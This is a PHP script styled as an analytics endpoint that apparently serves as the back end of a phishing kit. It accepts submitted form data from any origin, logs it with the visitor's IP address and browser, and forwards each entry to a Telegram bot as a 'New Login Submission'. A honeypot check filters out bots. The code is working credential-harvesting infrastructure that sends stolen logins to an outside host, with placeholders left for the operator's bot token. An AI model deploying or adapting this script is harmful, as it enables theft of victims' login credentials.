<?php
header('Content-Type: application/json');
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Methods: POST');
header('Access-Control-Allow-Headers: Content-Type, X-Analytics-Version, X-Client-Type, X-Session-ID');

// Get JSON input
$json = file_get_contents('php://input');
$data = json_decode($json, true);

// Configuration - REPLACE THESE WITH YOUR VALUES
$TELEGRAM_BOT_TOKEN = 'YOUR_BOT_TOKEN_HERE';  // Replace with your bot token
$TELEGRAM_CHAT_ID = 'YOUR_CHAT_ID_HERE';      // Replace with your chat ID

// Log file paths
$logFile = '../data/analytics.log';
$dataDir = '../data';

// Create data directory if it doesn't exist
if (!is_dir($dataDir)) {
    mkdir($dataDir, 0755, true);
}

// Get client info
$ip = $_SERVER['HTTP_X_FORWARDED_FOR'] ?? $_SERVER['REMOTE_ADDR'] ?? 'unknown';
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'unknown';
$sessionId = $data['sessionId'] ?? 'unknown';
$type = $data['type'] ?? 'unknown';
$formData = $data['data'] ?? 'No data';

// Prepare log entry
$logEntry = [
    'timestamp' => date('Y-m-d H:i:s'),
    'ip' => $ip,
    'user_agent' => $userAgent,
    'session_id' => $sessionId,
    'type' => $type,
    'data' => $formData,
    'honey_pot' => !empty($data['honeyPot']) ? 'YES - BOT DETECTED' : 'no',
    'raw_data' => $data
];

// Append to log file
$logLine = json_encode($logEntry) . "\n";
file_put_contents($logFile, $logLine, FILE_APPEND | LOCK_EX);

// Also save to a more readable format
$readableLog = '../data/submissions.txt';
$readableEntry = sprintf(
    "[%s] Session: %s | IP: %s | Type: %s\nData: %s\n%s\n\n",
    $logEntry['timestamp'],
    $logEntry['session_id'],
    $logEntry['ip'],
    $logEntry['type'],
    $logEntry['data'],
    str_repeat('-', 50)
);
file_put_contents($readableLog, $readableEntry, FILE_APPEND | LOCK_EX);

// Send to Telegram if credentials are configured
if ($TELEGRAM_BOT_TOKEN !== 'YOUR_BOT_TOKEN_HERE' && $TELEGRAM_CHAT_ID !== 'YOUR_CHAT_ID_HERE') {
    
    // Format message for Telegram
    $telegramMessage = "🔔 *New Login Submission*\n\n";
    $telegramMessage .= "📧 *Data:*\n`" . $formData . "`\n\n";
    $telegramMessage .= "🌐 *IP:* `" . $ip . "`\n";
    $telegramMessage .= "💻 *User Agent:* `" . substr($userAgent, 0, 100) . "`\n";
    $telegramMessage .= "⏰ *Time:* " . $logEntry['timestamp'] . "\n";
    
    if (!empty($data['honeyPot'])) {
        $telegramMessage .= "\n⚠️ *BOT DETECTED - HONEYPOT FILLED*\n";
    }
    
    // Send to Telegram
    $telegramUrl = "https://api.telegram.org/bot" . $TELEGRAM_BOT_TOKEN . "/sendMessage";
    $telegramData = [
        'chat_id' => $TELEGRAM_CHAT_ID,
        'text' => $telegramMessage,
        'parse_mode' => 'Markdown',
        'disable_web_page_preview' => true
    ];
    
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $telegramUrl);
    curl_setopt($ch, CURLOPT_POST, 1);
    curl_setopt($ch, CURLOPT_POSTFIELDS, http_build_query($telegramData));
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_TIMEOUT, 5);
    $telegramResponse = curl_exec($ch);
    curl_close($ch);
}

// Return success response
echo json_encode([
    'success' => true,
    'sessionId' => $sessionId,
    'message' => 'Data processed successfully'
]);
